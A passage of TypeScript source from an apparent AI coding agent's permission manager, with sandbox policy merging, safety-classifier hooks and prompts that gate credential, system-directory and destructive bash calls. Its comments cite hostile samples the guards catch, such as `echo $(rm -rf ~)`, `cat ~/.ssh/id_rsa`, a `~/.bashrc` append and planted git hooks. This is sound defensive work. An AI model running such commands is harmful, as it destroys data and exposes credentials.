   * tools (grep, glob) can EXCLUDE files the user forbade reading — the denied file's
   * matching lines (and even its path) never surface in results, in every output mode.
   * Collected from every `deny` rule targeting the read tool (`file_read`, its the reference
   * alias `Read`, or a tool-wide `*`) that carries a path glob; param-shaped rules
   * (`paramPattern`) and allow/ask rules are skipped. De-duped, order-preserving.
   * Mirrors the reference's `getFileReadIgnorePatterns(toolPermissionContext)`.
   */
  getFileReadIgnorePatterns(): string[] {
    const out: string[] = [];
    const seen = new Set<string>();
    for (const rule of this.rules) {
      if (rule.action !== 'deny' || !rule.pattern || rule.paramPattern) continue;
      if (!this.toolNameMatches(rule.tool, 'file_read')) continue;
      if (seen.has(rule.pattern)) continue;
      seen.add(rule.pattern);
      out.push(rule.pattern);
    }
    return out;
  }

  /**
   * PARITY (the reference's `/add-dir` → `SandboxManager.refreshConfig()` sync — add-dir.tsx
   * L86-94): project the given base sandbox policy with the CURRENT dynamic
   * `allowedReadRoots` folded into `filesystem.allowWrite`, so a directory widened
   * into the workspace at runtime (via `/add-dir`, `--context-file`/`--image`, or an
   * approved out-of-workspace read) is ALSO mounted into the bash container, not just
   * granted in the in-process permission layer.
   *
   * Without this the two guard layers diverge: the permission surface reports the
   * added directory as allowed while the container sandbox still mounts only
   * `projectDir`, so a sandboxed `bash` silently cannot reach a directory the user
   * believes was added (and `/remove-dir` likewise narrows the mount set again, since
   * the projection is recomputed from the live root set each turn).
   *
   * It ALSO folds the active `web_fetch` domain allow/deny rules into
   * `network.allowedHosts`/`deniedHosts`, so the SAME per-domain allowlist that
   * governs the WebFetch tool also governs in-sandbox outbound traffic (parity:
   * the reference's sandbox-adapter, which derives sandbox network domains from WebFetch
   * permission rules). Without this the sandbox network allowlist is never
   * populated from permissions and a sandboxed `curl example.com` is unrestricted
   * even when the user allowed only `web_fetch(github.com)`.
   *
   * Returns `base` unchanged when there is no policy (bash runs on the host, already
   * covered by the permission layer) or when neither extra roots nor web_fetch
   * domain rules are present — the fold only ever ADDS roots/domains. Caller-supplied
   * `filesystem.allowWrite` and `network` entries are preserved and de-duplicated.
   */
  getEffectiveSandboxPolicy(base: SandboxPolicy | undefined): SandboxPolicy | undefined {
    if (!base) return base;
    const roots = [...this.allowedReadRoots.keys()];
    const { allow: fetchAllow, deny: fetchDeny } = this.extractWebFetchSandboxDomains();
    if (roots.length === 0 && fetchAllow.length === 0 && fetchDeny.length === 0) return base;
    let out: SandboxPolicy = base;
    if (roots.length > 0) {
      const existing = base.filesystem?.allowWrite ?? [];
      const merged = [...existing];
      const seen = new Set(existing.map((p) => path.normalize(p)));
      for (const r of roots) {
        const norm = path.normalize(r);
        if (seen.has(norm)) continue;
        seen.add(norm);
        merged.push(r);
      }
      out = { ...out, filesystem: { ...out.filesystem, allowWrite: merged } };
    }
    if (fetchAllow.length > 0 || fetchDeny.length > 0) {
      const net = { ...out.network };
      if (fetchAllow.length > 0) net.allowedHosts = [...new Set([...(net.allowedHosts ?? []), ...fetchAllow])];
      if (fetchDeny.length > 0) net.deniedHosts = [...new Set([...(net.deniedHosts ?? []), ...fetchDeny])];
      out = { ...out, network: net };
    }
    return out;
  }

  /**
   * Collect the domains named by the active `web_fetch` allow/deny rules so they
   * can seed the sandbox outbound network allowlist/denylist. AMI's canonical
   * WebFetch rule content IS the bare domain (`web_fetch(example.com)` /
   * `web_fetch(*.github.com)`; see {@link validatePermissionRule}); a tool-wide
   * rule (no pattern, or `*`) names no specific domain and is skipped. Deny rules
   * feed `deniedHosts` (which wins over `allowedHosts` in the sandbox backend).
   */
  private extractWebFetchSandboxDomains(): { allow: string[]; deny: string[] } {
    const allow: string[] = [];
    const deny: string[] = [];
    for (const rule of this.rules) {
      if (normalizeToolName(rule.tool) !== 'web_fetch') continue;
      const domain = rule.pattern?.trim();
      if (!domain || domain === '*') continue;
      if (rule.action === 'allow') allow.push(domain);
      else if (rule.action === 'deny') deny.push(domain);
    }
    return { allow, deny };
  }

  /**
   * Thread the active bash isolation policy into the permission layer so
   * {@link SandboxPolicy.autoAllowBashIfSandboxed} can be honored in {@link check}.
   * The engine calls this once at construction with its `EngineConfig.sandbox`.
   * Passing `undefined` disables the behavior (bash is gated exactly as before).
   */
  setSandboxPolicy(policy: SandboxPolicy | undefined): void {
    this.sandboxPolicy = policy;
  }

  /**
   * Inject the host-sandbox eligibility resolver (core's `commandWillBeHostSandboxed`,
   * pre-bound by the engine with the active exemption/platform options). Enables the
   * HOST-mode arm of {@link SandboxPolicy.autoAllowBashIfSandboxed}: a command that
   * WILL be host-sandboxed is auto-allowed, while a sandbox-incompatible command falls
   * through to a regular permission prompt. Passing `undefined` makes host-mode
   * auto-allow inert (container-mode behavior is unchanged).
   */
  setSandboxEligibilityResolver(resolver: ((command: string) => boolean) | undefined): void {
    this.sandboxEligibilityResolver = resolver;
  }

  /**
   * Install a least-privilege {@link ToolCapabilityCeiling} for this manager's
   * engine (parity: the reference's forked-agent `canUseTool`). The ceiling is a HARD cap
   * enforced ahead of every mode: it can only deny (never grant), so a forked skill
   * sub-agent can be confined to read-only bash + writes within a directory even when
   * its ambient mode is auto-allow. The engine sets this per sub-engine from
   * `EngineConfig.capabilityCeiling`. Passing `undefined` disables it.
   */
  setCapabilityCeiling(ceiling: ToolCapabilityCeiling | undefined): void {
    this.capabilityCeiling = ceiling;
  }

  /**
   * Register a resolver that reports whether a tool call is DESTRUCTIVE (irreversible:
   * delete / overwrite / send) for the given input, generalizing the bash
   * destructive-command guard to ANY tool (parity: the reference's `Tool.isDestructive(input)`).
   * When it returns true for a call, an over-broad `allow` rule is downgraded to an
   * explicit prompt in `ask` mode — exactly like a destructive bash command — so a
   * wildcard allow can never silently auto-approve an irreversible operation.
   * The engine injects a resolver backed by each tool's `ToolDefinition.isDestructive`.
   * Passing `undefined` disables the generic guard (bash destructiveness still applies).
   */
  setToolDestructiveResolver(
    fn: ((toolName: string, input: Record<string, unknown>) => boolean) | undefined,
  ): void {
    this.toolDestructiveResolver = fn;
  }

  /**
   * Register (or clear, with `undefined`) the autonomous-mode safety classifier
   * ({@link AutoModeSafetyClassifier}). When set, {@link check} consults it on the
   * auto-approve path of the autonomous modes and lets it DOWNGRADE a would-be
   * auto-approval to `ask`/`deny` with a recorded reason. The deterministic engine is
   * the floor — the classifier can only tighten it, never loosen it — and any
   * `undefined`/`allow`/throw FAILS OPEN to the deterministic decision. The engine
   * injects a concrete (e.g. model-backed) classifier here; unset leaves autonomous
   * behavior byte-for-byte unchanged. Parity: the reference's transcript/yolo classifier gate.
   */
  setAutoModeSafetyClassifier(fn: AutoModeSafetyClassifier | undefined): void {
    this.autoModeSafetyClassifier = fn;
  }

  /** Whether an autonomous-mode safety classifier is currently installed. */
  hasAutoModeSafetyClassifier(): boolean {
    return this.autoModeSafetyClassifier !== undefined;
  }

  /**
   * Register (or clear, with `undefined`) a listener fired when the installed
   * {@link setAutoModeSafetyClassifier} STARTS and FINISHES evaluating a tool call.
   * It is invoked with `(true, toolName)` immediately before the async classifier
   * query and `(false, toolName)` once it settles (success, `undefined`, or error) —
   * only when a classifier actually runs for the call. The engine wires this to emit a
   * `classifier_checking` {@link import('./types').EngineEvent} and update the
   * {@link import('./tool-confirmation').ToolConfirmationService} in-flight set. Parity:
   * the reference's `setClassifierChecking`/`clearClassifierChecking` subscribable signal.
   */
  setClassifierCheckingListener(
    fn: ((checking: boolean, toolName: string) => void) | undefined,
  ): void {
    this.classifierCheckingListener = fn;
  }

  /**
   * Register (or clear, with `undefined`) the SPECULATIVE bash-command classifier
   * ({@link SpeculativeBashClassifier}) — the interactive ASK-path grace-race
   * optimization. When set, the engine primes a check for a bash command via
   * {@link primeSpeculativeBashCheck} the moment it needs a decision, then — if the
   * deterministic check resolves to `ask` — calls {@link resolveSpeculativeBashApproval}
   * right before prompting: a HIGH-confidence match that settles inside the grace
   * window auto-approves the command without a prompt. It can only ever turn a
   * would-be prompt into an allow (never deny, never loosen a hardline/deny, which
   * resolve before the ask path). Unset leaves the prompt path byte-for-byte
   * unchanged. Parity: the reference's speculative bash classifier
   * (`bashPermissions.ts` + the race in `useCanUseTool.tsx`). `ttlMs` bounds how
   * long a primed-but-unconsumed check stays live.
   */
  setSpeculativeBashClassifier(
    fn: SpeculativeBashClassifier | undefined,
    options: { ttlMs?: number } = {},
  ): void {
    this.speculativeClassifierCache = fn
      ? new SpeculativeClassifierCache({ classifier: fn, ttlMs: options.ttlMs })
      : undefined;
  }

  /** Whether a speculative bash classifier is currently installed. */
  hasSpeculativeBashClassifier(): boolean {
    return this.speculativeClassifierCache !== undefined;
  }

  /**
   * Prime (start, in the background) a speculative classifier check for a bash
   * `command` so its verdict may be ready by the time a prompt would be shown.
   * No-op when no classifier is installed, and idempotent per command (one in-flight
   * check at a time). Called by the engine as soon as a bash command needs a
   * decision.
   */
  primeSpeculativeBashCheck(command: string): void {
    this.speculativeClassifierCache?.prime(command);
  }

  /**
   * Resolve a primed speculative check for `command`, racing it against `graceMs`.
   * Returns the matched rule description (auto-approve — the engine skips the prompt
   * and allows the command) ONLY when a high-confidence match settles inside the
   * grace window; otherwise `null` (the engine proceeds with the interactive prompt).
   * No-op (`null`) when no classifier is installed or the command was never primed.
   * Called by the engine after {@link check} returns `ask` for a bash command.
   */
  async resolveSpeculativeBashApproval(
    command: string,
    graceMs: number = DEFAULT_SPECULATIVE_GRACE_MS,
  ): Promise<string | null> {
    if (!this.speculativeClassifierCache) return null;
    return this.speculativeClassifierCache.resolveApproval(command, graceMs);
  }

  /**
   * The WHILE-OPEN counterpart of {@link resolveSpeculativeBashApproval}: once the
   * grace race has missed and the interactive prompt is ALREADY on screen, the primed
   * check keeps running; this awaits it to completion and auto-approves the open prompt
   * iff it is a high-confidence match AND the caller's {@link PendingPromptLatch} still
   * permits it (the user has not interacted and nothing else resolved the dialog).
   * Returns the matched description (auto-approve — the UI tears down the dialog and
   * allows the command) or `null` (leave the prompt for the user). No-op (`null`) when
   * no classifier is installed or the command was never primed. The frontend feeds the
   * latch user interactions ({@link PendingPromptLatch.onUserInteraction}) and terminal
   * answers ({@link PendingPromptLatch.claimManualResolve}) so a pressed key can never
   * race-lose to an in-flight auto-approval. Mirrors the reference's background
   * `executeAsyncClassifierCheck` on an open permission dialog (`interactiveHandler.ts`).
   */
  async resolveSpeculativeBashApprovalWhileOpen(
    command: string,
    latch: PendingPromptLatch,
  ): Promise<string | null> {
    if (!this.speculativeClassifierCache) return null;
    return this.speculativeClassifierCache.resolveWhileOpen(command, latch);
  }

  /** Drop every cached speculative check (e.g. on session reset). No-op when no
   *  classifier is installed. */
  clearSpeculativeBashChecks(): void {
    this.speculativeClassifierCache?.clear();
  }

  /**
   * Consult the injected {@link AutoModeSafetyClassifier} for a tool call the
   * deterministic engine is about to auto-approve in an autonomous mode. Returns the
   * (possibly downgraded) verdict. No classifier, an allowlisted-safe tool
   * ({@link isAutoModeSafeTool} — skip the check, mirroring the reference's
   * SAFE_YOLO_ALLOWLISTED_TOOLS fast-path), an `undefined`/`allow` verdict, or a
   * thrown error all FAIL OPEN to `allow`. A downgrade to `ask`/`deny` records the
   * denial (source `'classifier'`) and stashes its reason for
   * {@link deriveDecisionReason}.
   */
  private async applyAutoModeSafetyClassifier(
    toolName: string,
    input: Record<string, unknown>,
  ): Promise<'allow' | 'ask' | 'deny'> {
    const classifier = this.autoModeSafetyClassifier;
    // Fast path: no classifier, or a tool the auto-mode allowlist already deems safe
    // (read-only / coordination) — never spend a classifier call on it.
    if (!classifier || isAutoModeSafeTool(toolName)) return 'allow';
    let verdict: AutoModeSafetyVerdict | undefined;
    // Bracket the async consult with the in-flight CHECKING signal so a frontend can
    // show "safety check in progress" while the classifier query runs. Fired ONLY here
    // (an actual consult), never on the fast-path allow above. The `false` transition
    // runs in `finally` so a thrown/rejected classifier still clears the signal.
    this.classifierCheckingListener?.(true, toolName);
    try {
      verdict = await classifier({ toolName, input, mode: this.mode, staticDecision: 'allow' });
    } catch {
      // Classifier failure must never BLOCK an otherwise-allowed autonomous call:
      // fall back to the deterministic auto-approval (parity: classifier error →
      // static decision). The static engine already screened for hardlines/denies.
      return 'allow';
    } finally {
      this.classifierCheckingListener?.(false, toolName);
    }
    // `allow`, an explicit `passthrough` abstain, or no verdict all FAIL OPEN to
    // the deterministic auto-approval — the classifier declined to tighten it, so
    // no downgrade reason or denial is recorded. `passthrough` is the first-class
    // "no opinion" spelling of returning `undefined` (parity: the reference's passthrough
    // falling through to the normal flow).
    if (!verdict || verdict.decision === 'allow' || verdict.decision === 'passthrough') return 'allow';
    // Downgrade. Carry the reason to deriveDecisionReason so the prompt / denial
    // message can explain WHY the classifier gated this autonomous call.
    this._pendingClassifierReason = verdict.reason ?? '';
    // A `deny` is a genuine block → record it (source 'classifier') so it surfaces in
    // the recent-denials log and feeds the circuit breaker. An `ask` only turns the
    // silent auto-approval into an interactive prompt (not a denial of intent), so it
    // is NOT recorded — matching how a mode-driven `ask` does not trip the breaker.
    if (verdict.decision === 'deny') {
      const display = typeof input.command === 'string' ? input.command : toolName;
      this.recordDenial(display, 'classifier', verdict.reason, 'auto-mode');
    }
    return verdict.decision;
  }

  /**
   * Whether this tool call is destructive: a destructive bash command (keyed off the
   * command classifier) OR any tool the injected {@link setToolDestructiveResolver}
   * resolver flags for this input. Single source of truth for the allow→ask downgrade
   * and its reason attribution, so both stay in lockstep.
   */
  private isDestructiveToolUse(toolName: string, input: Record<string, unknown>): boolean {
    if (toolName === 'bash' && typeof input.command === 'string') {
      return classifyBashCommandFn(input.command) === 'destructive';
    }
    return this.toolDestructiveResolver?.(toolName, input) === true;
  }

  /**
   * Whether a bash command would be auto-approved by the `autoAllowBashIfSandboxed`
   * knob (OPT-IN; OFF unless set to exactly `true`, so the default bash prompt is
   * unchanged). Two arms, both requiring the sandbox to be the safety boundary:
   *   - CONTAINER mode: EVERY command runs in a container (host FS not mounted), so
   *     every command is auto-allowed.
   *   - HOST mode (non-container): auto-allow ONLY the commands that WILL actually be
   *     wrapped by the host (unshare) auto-sandbox — reported by the injected
   *     {@link sandboxEligibilityResolver}. A sandbox-incompatible command returns
   *     false here and falls through to a regular permission prompt (parity: the reference's
   *     "auto-allow" sandbox mode — try sandboxed, else regular permissions).
   * the reference's enterprise `sandbox.autoAllowBashIfSandboxed`.
   */
  /**
   * Would `dangerouslyDisableSandbox` on this bash call actually run it outside a sandbox it would otherwise get? No when
   * policy locks the escape hatch (the bash tool ignores the flag), or in host mode when the command would not be
   * sandboxed anyway (sandbox switched off, platform not enabled, command exempt), as reported by the engine's
   * eligibility resolver. Container mode, or no resolver, keeps it in effect: the flag can widen a container's network.
   */
  private sandboxEscapeTakesEffect(input: Record<string, unknown>): boolean {
    if (this.sandboxPolicy?.allowUnsandboxedCommands === false || isSandboxEscapeDisabled()) return false;
    if (this.sandboxPolicy?.mode === 'container') return true;
    if (!this.sandboxEligibilityResolver || typeof input.command !== 'string') return true;
    return this.sandboxEligibilityResolver(input.command) === true;
  }

  private bashAutoAllowedBySandbox(toolName: string, input: Record<string, unknown>): boolean {
    if (toolName !== 'bash' || typeof input.command !== 'string') return false;
    if (this.sandboxPolicy?.autoAllowBashIfSandboxed !== true) return false;
    // dangerouslyDisableSandbox cannot override the sandbox, but if the model asked for
    // it we still prompt (handled earlier in check); never silently auto-allow here.
    if (coerceBool(input.dangerouslyDisableSandbox)) return false;
    // Container mode: the container is the boundary → every command is auto-allowed.
    if (this.sandboxPolicy.mode === 'container') return true;
    // Host mode: auto-allow only the commands that WILL be host-sandboxed; others
    // fall through to the normal prompt.
    return this.sandboxEligibilityResolver?.(input.command) === true;
  }

  // -------------------------------------------------------------------------
  // Auto-mode / classifier denial store (recency-ordered, bounded, displayable)
  // -------------------------------------------------------------------------

  private _recentDenials: RecentDenial[] = [];
  private readonly MAX_RECENT_DENIALS = 100;

  /** Recency-ordered (newest-first) snapshot of recorded denials. */
  getRecentDenials(): readonly RecentDenial[] {
    return this._recentDenials;
  }

  /** Clear the recorded-denial log (but not the circuit-breaker counters). */
  clearRecentDenials(): void {
    this._recentDenials = [];
  }

  // -------------------------------------------------------------------------
  // Core permission check
  // -------------------------------------------------------------------------

  /**
   * Sensitive-path safety check of the host-sandboxed bash auto-allow
   * (`autoAllowBashIfSandboxed` in ask / acceptEdits). Returns true when the
   * invocation touches a credential path, a system directory, or a sensitive config
   * path (read or write), because the host filesystem stays reachable under that
   * sandbox. The autonomous modes use {@link autonomousSafetyRequiresPrompt}.
   */
  private sensitivePathRequiresPrompt(command: string): boolean {
    return this.credentialOrSystemPathRequiresPrompt('bash', { command })
      || bashCommandTouchesSensitivePath(command);
  }

  /** HARD tier: credential read/exfil, system-dir write, catastrophic removal. Never overridable by a rule. */
  private credentialOrSystemPathRequiresPrompt(
    toolName: string,
    input: Record<string, unknown>,
  ): boolean {
    if (toolName === 'bash' && typeof input.command === 'string') {
      if (commandTargetsCredentialPath(input.command)) return true;
      if (commandTargetsSystemDir(input.command)) return true;
      // A catastrophic rm/rmdir target (root, home, any direct child of root, a
      // drive root, a `/*` wildcard) must confirm even under a blanket auto-allow.
      if (commandHasDangerousRemoval(input.command)) return true;
    }
    return false;
  }

  /**
   * Is `target` (absolute, or relative to the working directory) inside a team scratchpad folder this agent was granted?
   * Read from the rules as they are now: a lead is granted its scratchpad when it creates the team, after this manager exists.
   */
  private inTeamScratchpad(target: string): boolean {
    const dirs = teamScratchpadDirsOf(this.rules);
    if (dirs.length === 0) return false;
    const abs = this.resolveForCheck(target, process.cwd());
    return dirs.some((dir) => {
      const root = this.resolveForCheck(dir, process.cwd());
      return abs === root || abs.startsWith(root + path.sep);
    });
  }

  /**
   * Does this bash command WRITE (redirect / tee / cp / mv / touch / mkdir / …) into a sensitive config
   * location ({@link SENSITIVE_SAFETY_PATHS}: `.git/hooks`, `~/.bashrc`, `.vscode/`, …)?
   * The executor's "safe command" fast-path must not skip {@link check} for such a
   * command — `echo x >> ~/.bashrc` classifies as safe (output redirection) yet
   * is a self-reconfig / hook-execution vector that every mode's sensitive-path tier
   * is meant to confirm. A location the user allowed for the session
   * ({@link grantSensitiveConfigWrites}) no longer counts.
   */
  bashWritesSensitiveConfigPath(command: string): boolean {
    if (typeof command !== 'string') return false;
    return this.sensitiveConfigWriteRequiresPrompt('bash', { command });
  }

  /**
   * The sensitive config locations ({@link SENSITIVE_SAFETY_PATHS}) this call WRITES:
   * a bash redirect / tee / cp / mv / `sed -i` / … target, or the `file_path` of a
   * file_edit / file_write. Empty when the call only reads such a location.
   */
  sensitiveConfigWriteTargets(toolName: string, input: Record<string, unknown>): string[] {
    if (toolName === 'bash' && typeof input.command === 'string') {
      return [...new Set(collectCreateOrWriteTargets(input.command).filter(t => pathTouchesSensitiveSafetyPath(t)))];
    }
    if ((toolName === 'file_edit' || toolName === 'file_write') &&
        typeof input.file_path === 'string' && input.file_path !== '' &&
        pathTouchesSensitiveSafetyPath(input.file_path) && !this.inTeamScratchpad(input.file_path)) {
      return [input.file_path];
    }
    return [];
  }

  /** Comparison key of a granted write target: home-expanded, absolute, normalized, and
   *  case-folded on case-insensitive filesystems. */
  private configWriteGrantKey(target: string): string {
    let resolved = target;
    try { resolved = expandPath(target); } catch { /* an unexpandable target keeps its raw form */ }
    return normalizeCaseForComparison(path.normalize(resolved));
  }

  /**
   * CONFIG tier as the autonomous modes apply it: the call WRITES a sensitive config
   * location the user has not allowed for this session. Reading one does not prompt:
   * secrets are the credential tier's job, and that tier still covers reads.
   */
  private sensitiveConfigWriteRequiresPrompt(toolName: string, input: Record<string, unknown>): boolean {
    return this.sensitiveConfigWriteTargets(toolName, input)
      .some(t => !this.sessionConfigWriteGrants.has(this.configWriteGrantKey(t)));
  }

  /**
   * Safety tiers of the autonomous modes (`auto-allow`, `auto`, `bypassPermissions`,
   * plan with bypass, auto during plan): credential / system-dir / catastrophic-removal
   * calls always prompt; a write into a sensitive config location prompts until the
   * user allows it for the session.
   */
  private autonomousSafetyRequiresPrompt(toolName: string, input: Record<string, unknown>): boolean {
    return this.credentialOrSystemPathRequiresPrompt(toolName, input)
      || this.sensitiveConfigWriteRequiresPrompt(toolName, input);
  }

  /**
   * Does this call ask on every invocation, whatever the user answered before?
   * True for credential reads, system-directory writes, catastrophic removals and the
   * synthetic permission-test tool: no "Allow always" answer, session approval or
   * rule can make them run without asking.
   */
  promptsEveryTime(toolName: string, input: Record<string, unknown>): boolean {
    return toolName === TESTING_PERMISSION_TOOL_NAME || this.credentialOrSystemPathRequiresPrompt(toolName, input);
  }

  /**
   * Remember for this session that the user allowed this call's writes into sensitive
   * config locations ("Allow always" on that prompt), so writing the same location
   * again does not prompt. Only the config tier is grantable: credential, system-dir
   * and catastrophic-removal calls keep prompting. Returns the targets granted.
   */
  grantSensitiveConfigWrites(toolName: string, input: Record<string, unknown>): string[] {
    const targets = this.sensitiveConfigWriteTargets(toolName, input);
    if (targets.length === 0) return targets;
    for (const t of targets) this.sessionConfigWriteGrants.add(this.configWriteGrantKey(t));
    this._memo?.clear();
    this.traceMutation(`Allowed writes for this session: ${targets.join(', ')}`);
    this.notifyPermissionStateChanged();
    return targets;
  }

  /**
   * Does an explicit user allow rule cover this exact call (and no deny/ask rule
   * does)? Used by the executor's workspace-boundary guard so a standing grant such
   * as `bash(*)` / `file_read(*)` is honored for out-of-workspace reads instead of
   * prompting a second time for a call the user already approved wholesale.
   */
  hasExplicitAllowRuleFor(toolName: string, input: Record<string, unknown>): boolean {
    if (this.anyDenyMatches(toolName, input) || this.anyAskMatches(toolName, input)) return false;
    return this.matchedAllowRule(toolName, input) !== undefined;
  }

  /**
   * Check whether a tool invocation is allowed, denied, or needs user input.
   *
   * In the autonomous modes a bash command's `$(…)` and backtick substitutions are judged as commands of their own as
   * well: their fast paths saw `echo $(rm -rf ~)` as an `echo` and allowed it. The verdict is the strictest of the
   * whole command, the command around the substitutions and each command inside them, so this only ever tightens.
   * The other modes already decompose substitutions for deny rules and destructive commands.
   */
  async check(
    toolName: string,
    input: Record<string, unknown>,
  ): Promise<'allow' | 'deny' | 'ask'> {
    if (toolName !== 'bash' || typeof input.command !== 'string' || !hasCommandSubstitution(input.command) ||
        !AUTONOMOUS_SUBSTITUTION_MODES.has(this.mode)) {
      return this.checkWhole(toolName, input);
    }
    const split = splitCommandSubstitutions(input.command);
    // A part equal to the command itself (`echo '$(x)'` splits into itself) is judged once, below: recursing on it
    // never ended.
    const parts = split ? [split.outer, ...split.inner].filter(part => part !== input.command) : [];
    let strictest: 'allow' | 'deny' | 'ask' = 'allow';
    for (const command of parts) {
      const v = await this.check(toolName, { ...input, command });
      if (VERDICT_RANK[v] > VERDICT_RANK[strictest]) strictest = v;
    }
    // Last, so the reason slots describe the command as written.
    const whole = await this.checkWhole(toolName, input);
    return VERDICT_RANK[whole] >= VERDICT_RANK[strictest] ? whole : strictest;
  }

  private async checkWhole(
    toolName: string,
    input: Record<string, unknown>,
  ): Promise<'allow' | 'deny' | 'ask'> {
    // Clear any stale classifier-downgrade reason from a previous call so a verdict
    // this run that is NOT classifier-driven is never mis-attributed (the slot is set
    // only by applyAutoModeSafetyClassifier and consumed by deriveDecisionReason).
    this._pendingClassifierReason = undefined;

    // PARITY (additive): the env-gated synthetic permission-flow test fixture
    // (testing_permission) UNCONDITIONALLY triggers the permission prompt in every
    // mode — mirroring the reference's TestingPermissionTool.checkPermissions(), which
    // always returns {behavior:'ask'}. It is a side-effect-free, test-only tool whose
    // sole purpose is to drive the ask → allow/deny path deterministically. Hard stops
    // still win: deny-all (there is no interactive prompt to answer) denies, and an
    // explicit user deny rule denies; otherwise every mode asks (no standing allow rule
    // can silently auto-approve it). Placed first so no mode fast-path can bypass it.
    if (toolName === TESTING_PERMISSION_TOOL_NAME) {
      if (this.mode === 'deny-all') return 'deny';
      if (this.anyDenyMatches(toolName, input)) return 'deny';
      return 'ask';
    }

    // Hardline safety — unconditional, overrides all modes including auto-allow
    if (toolName === 'bash' && typeof input.command === 'string') {
      const hardline = detectHardlineCommand(input.command);
      if (hardline.blocked) return 'deny';

      // Disguised-bare-repo guard: running git from a cwd that has been made to look
      // like a bare git repo makes git treat the cwd as the git dir and execute
      // attacker-planted hooks (sandbox escape). Force an explicit prompt for any
      // git invocation from such a cwd — even under auto-allow/bypass — so the hook
      // execution can never be silently auto-allowed. deny-all still denies below.
      if (this.mode !== 'deny-all' &&
          commandInvokesGit(input.command) &&
          isDisguisedBareGitRepo()) {
        return 'ask';
      }
    }

    // Least-privilege capability ceiling (parity: the reference's forked-agent canUseTool).
    // A HARD cap on a forked/background sub-agent — enforced ahead of every mode, so a
    // non-read-only bash command or a write outside the confined roots is denied even
    // under auto-allow/bypass. Inert (never set) for the main engine.
    if (this.capabilityCeiling) {
      const denial = evaluateToolCeiling(
        this.capabilityCeiling,
        toolName,
        input,
        isReadOnlyBashCommand,
      );
      if (denial) return 'deny';
    }

    // dangerouslyDisableSandbox requires explicit confirmation whenever it would turn a sandbox off. When it changes
    // nothing it is judged like any other command: it asked even in yolo with the sandbox switched off.
    if (toolName === 'bash' && coerceBool(input.dangerouslyDisableSandbox) && this.sandboxEscapeTakesEffect(input)) {
      if (this.mode === 'deny-all') return 'deny';
      return 'ask';
    }

    // Scratchpad carve-out (parity: the reference's per-session scratchpad read+write
    // allowlist, utils/permissions/filesystem.ts L384-424). A file read/write WITHIN
    // the operator-configured scratchpad dir (SUPERINFERENCE_SCRATCHPAD_DIR) is
    // auto-allowed without a prompt in EVERY mode — honoring the promise the system
    // prompt already makes to the model (buildScratchpadSection: "writable without a
    // permission prompt"), which the permission layer previously did not keep. An
    // explicit user deny rule still wins (anyDenyMatches below); the credential/system
    // forbidden guard inside isScratchpadToolCall still denies a mis-pointed dir; and
    // a scratchpad target is never routed through the bash classifier (file tools only),
    // so this cannot widen command execution.
    if (this.isScratchpadToolCall(toolName, input) && !this.anyDenyMatches(toolName, input)) {
      return 'allow';
    }

    // autoAllowBashIfSandboxed (the reference-parity, OPT-IN): when the policy runs every
    // bash command inside a container, the container — not the prompt — is the
    // safety boundary (the host filesystem is not mounted), so an operator who set
    // sandbox.autoAllowBashIfSandboxed=true wants bash to run without a prompt in
    // the normally prompt-driven modes (ask / acceptEdits). In HOST mode only the
    // commands that WILL be host-sandboxed take this path; sandbox-incompatible ones
    // fall through to the normal prompt. Hardline blocks and dangerouslyDisableSandbox
    // (both above) and explicit user deny rules still win; deny-all/plan keep denying
    // and auto-allow/bypass already allow, so this only changes behavior in
    // ask/acceptEdits.
    if ((this.mode === 'ask' || this.mode === 'acceptEdits') &&
        this.bashAutoAllowedBySandbox(toolName, input) &&
        !this.anyDenyMatches(toolName, input) &&
        // HOST mode still prompts for sensitive-path reads/writes: the host filesystem
        // IS reachable under the unshare sandbox (unlike container mode where it is not
        // mounted), so a credential read / system-dir write must not silently bypass the
        // prompt. Container mode keeps the full no-prompt behavior (FS not mounted).
        (this.sandboxPolicy?.mode === 'container' || !this.sensitivePathRequiresPrompt(input.command as string))) {
      return 'allow';
    }

    // Auto-allow plain `--help` invocations (parity: the reference's `isHelpCommand`
    // prefix-extraction bypass). A bare help request (`git commit --help`,
    // `python --help`) is side-effect-free, so it never needs a prompt in the
    // rule-evaluated modes — the user is not asked to grant a rule just to read a
    // tool's help text. Hardline blocks (handled above) and explicit user deny
    // rules still win; deny-all/plan keep denying; help forms routed through an
    // unsafe backend (`man -l`, `git help --web`) are excluded by isHelpCommand.
    if ((this.mode === 'ask' || this.mode === 'acceptEdits') &&
        toolName === 'bash' && typeof input.command === 'string' &&
        isHelpCommand(input.command) &&
        !this.anyDenyMatches(toolName, input)) {
      return 'allow';
    }

    // Fast path: mode-level overrides — but in auto-allow mode, explicit
    // deny rules still fire (Gap #32). M9: a matching deny UNCONDITIONALLY wins
    // over the auto-allow, regardless of rule order (an earlier allow can no
    // longer shadow a later deny). paramPattern rules stay skipped on this
    // fast-path (unchanged behavior); everything else is auto-allowed.
    if (this.mode === 'auto-allow') {
      if (this.anyDenyMatches(toolName, input, /* skipParamPattern */ true)) return 'deny';
      // Sensitive-path safety still fires even under yolo/auto-allow: a bash
      // credential read/exfil or system-dir write, or an edit to a sensitive
      // config path, must still prompt — mirroring the reference's safetyCheck (which
      // is applied in every mode) and the bypassPermissions handling below. This
      // closes the asymmetry where `cat ~/.ssh/id_rsa` was auto-allowed in yolo
      // even though file_read of the same path is forbidden. A sensitive config
      // location prompts only when written, and only until allowed for the session.
      if (this.autonomousSafetyRequiresPrompt(toolName, input)) return 'ask';
      return this.applyAutoModeSafetyClassifier(toolName, input);
    }
    // Screened autonomy: `auto` runs tool calls without a prompt (like auto-allow)
    // but screens EACH call for risk + prompt injection first, blocking the risky
    // ones so an autonomous run is bounded without interrupting the user. Ordering
    // mirrors the other autonomous branches: explicit user deny/ask rules win, then
    // sensitive-path safety prompts, then the per-call screen decides allow vs block
    // ({@link screenAutoModeToolCall}). A blocked call returns `deny`, which the
    // engine reports back so the model can try a different approach (the reference's auto
    // mode block-and-retry fallback).
    if (this.mode === 'auto') {
      if (this.anyDenyMatches(toolName, input, /* skipParamPattern */ true)) return 'deny';
      if (this.anyAskMatches(toolName, input)) return 'ask';
      if (this.autonomousSafetyRequiresPrompt(toolName, input)) return 'ask';
      // Static screen first; only when IT allows does the injected classifier get a
      // chance to tighten the verdict (a screen-blocked call is already `deny`/`ask`).
      const screened = screenAutoModeToolCall(toolName, input).decision;
      if (screened !== 'allow') return screened;
      return this.applyAutoModeSafetyClassifier(toolName, input);
    }
    if (this.mode === 'deny-all') return 'deny';

    if (this.mode === 'bypassPermissions') {
      // Explicit user deny rules are BYPASS-IMMUNE: a `{tool, action:'deny'}` rule
      // fires even in bypassPermissions mode, before the blanket auto-allow — so a
